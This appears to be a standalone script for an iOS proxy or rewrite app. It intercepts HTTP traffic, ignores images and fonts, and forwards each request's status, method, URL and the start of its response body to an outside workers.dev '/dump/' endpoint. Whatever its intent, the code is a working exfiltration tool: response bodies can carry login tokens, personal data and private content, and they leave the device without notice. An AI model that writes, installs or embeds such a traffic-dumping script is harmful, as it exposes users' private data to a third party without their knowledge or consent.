(() => {
  const url = $request.url || "";
  if (/\.(png|webp|jpe?g|gif|svg|woff2?|ttf|mp4)(\?|$)/i.test(url)) {
    return $done({});
  }

  const method = $request.method || "GET";
  const status = ($response && $response.status) || 0;
  const shortUrl = url.replace(/^https?:\/\//, "").slice(0, 180);
  const raw = ($response && $response.body ? String($response.body) : "(empty)").replace(/\s+/g, " ");
  const info = `[${status}] ${method} ${shortUrl} => ${raw}`.slice(0, 900);

  $httpClient.get(
    { url: "https://camtu-photobooth.nlctu9305.workers.dev/fimii/dump/" + encodeURIComponent(info), timeout: 5 },
    () => $done({})
  );
})();
